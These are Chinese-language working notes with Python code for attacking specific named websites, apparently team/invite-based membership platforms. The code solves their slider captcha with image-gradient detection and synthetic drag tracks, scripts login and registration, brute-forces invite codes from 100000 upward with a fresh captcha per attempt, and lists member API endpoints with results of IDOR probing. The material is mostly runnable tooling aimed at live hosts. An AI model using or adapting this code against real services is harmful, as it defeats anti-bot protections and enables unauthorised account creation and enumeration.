# 自绘滑块求解 + 注册/登录调用（2026-11 实测）

目标族：`webh5.rzcoz.com` / `gis20x.zglw-ops.top`（国投六网）、`guomeng.zglw-ops.top`（国梦）。
前提：签名信封（`X-XL-*`）已经能构造（gm_client / gis_secure 风格：public-key → handshake → secure_post）。

## 1) 滑块定位 + 过验证

```python
import base64, numpy as np, cv2

def detect(bg_b64, slider_y, sw=54, sh=54):
    raw = base64.b64decode(bg_b64.split(',', 1)[-1])
    img = cv2.imdecode(np.frombuffer(raw, np.uint8), cv2.IMREAD_COLOR)
    gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY).astype(np.float32)
    y0 = int(slider_y); y1 = min(gray.shape[0], y0 + sh)
    band = gray[y0:y1, :]
    gx = np.abs(cv2.Sobel(band, cv2.CV_32F, 1, 0, ksize=3)).sum(axis=0)
    gxs = np.convolve(gx, np.ones(5)/5, mode="same")
    cands = [(float(gxs[x]), x) for x in range(6, len(gxs)-6)
             if gxs[x] == gxs[max(0,x-6):x+7].max() and gxs[x] > np.percentile(gxs, 80)]
    cands.sort(reverse=True)
    best = None
    for s1, x1 in cands[:12]:
        for s2, x2 in cands[:12]:
            if abs((x2 - x1) - sw) <= 4:
                score = s1 + s2
                if best is None or score > best[0]:
                    best = (score, min(x1, x2))
    return best[1] if best else (cands[0][1] if cands else 0)

def synth_track(move_x, duration_ms=2400, steps=40):
    track = []
    for i in range(steps + 1):
        p = i / steps
        x = int(round(move_x * (1 - (1 - p) ** 3)))
        t = max(0 if i == 0 else track[-1]['t'] + 12, int(duration_ms * p))
        track.append({'x': x, 'y': 0, 't': t})
    track[-1]['x'] = int(move_x); track[-1]['t'] = int(duration_ms)
    return track

def pass_captcha(c, scene, phone):
    init = c.plain('POST', '/api/client/auth/captcha/init',
                   {'scene': scene, 'phone': phone, 'deviceId': c.device_id})
    if init.get('code') != 200: return None
    d = init['data']; off = detect(d['backgroundImage'], d.get('sliderY') or 0)
    for delta in (0, -1, 1, -2, 2):
        v = c.plain('POST', '/api/client/auth/captcha/verify', {
            'captchaId': d['captchaId'], 'scene': scene, 'phone': phone,
            'deviceId': c.device_id, 'moveX': off + delta,
            'dragTrack': synth_track(off + delta)})
        if v.get('code') == 200:
            return v['data']          # {captchaId, captchaPassToken, expireSeconds:300}
        if v.get('code') != 20007:    # 非“位置错”就不要在同一个 captcha 上继续
            break
    return None
```

要点：`moveX` 是缺口**左边缘**；cap 图 320×180、滑块 54×54，`sliderY` 每次不同（图带不同，必须在对应行带上求梯度）。

## 2) 登录

```python
cap = pass_captcha(c, 'login', phone)
r = c.secure('POST', '/api/client/auth/login', {
    'phone': phone, 'loginPwd': pw, 'deviceId': c.device_id,
    'captchaId': cap['captchaId'], 'captchaPassToken': cap['captchaPassToken']})
token = r['data']['token']      # HS256 JWT, 7d
```

## 3) 注册（字段阶梯已确认）

```python
body = {'phone': phone, 'loginPwd': pw, 'payPwd': '123456', 'confirmPayPwd': '123456',
        'inviteCode': code, 'deviceId': c.device_id,
        'captchaId': cap['captchaId'], 'captchaPassToken': cap['captchaPassToken']}
r = c.secure('POST', '/api/client/auth/register', body)   # 200 成功
```

成功后退回的数据可能是空 `{}` —— **不要以为失败**，直接用同一 phone/loginPwd 走登录拿 token（实测 415 字符 JWT）。

## 4) 邀请码枚举（低段优先）

```python
for code in range(100000, 100201):
    cap = pass_captcha(c, 'register', phone)
    if not cap: continue
    r = c.secure('POST', '/api/client/auth/register', {**body_base, 'inviteCode': str(code),
                 'captchaId': cap['captchaId'], 'captchaPassToken': cap['captchaPassToken']})
    msg = r.get('message') or ''
    if '邀请码不存在' not in msg:      # 命中或已进下一步
        break
```

实测：`100000` → `邀请码不存在`；`100001` → `200 成功`。每次尝试都要新 captcha（token 单次用）。

## 5) 会员 API 调用形状

- 业务接口全部 `POST`；`GET` 返回 `500 系统繁忙`（服务端不支持，不代表不存在）。
- 常用：`/api/client/user/info`、`/api/client/zglw/user/profile`、`/api/client/zglw/home/index`、
  `/api/client/zglw/product/page`、`/api/client/team/summary`、`/api/client/team/level-detail`、`/api/client/kyc/submit`、`/api/client/common/upload`。
- `team/level-detail` 和 `user/info` 对 `userId/uid/parentId/id/phone` 参数全部忽略（self-scoped）——IDOR 默认是负的。
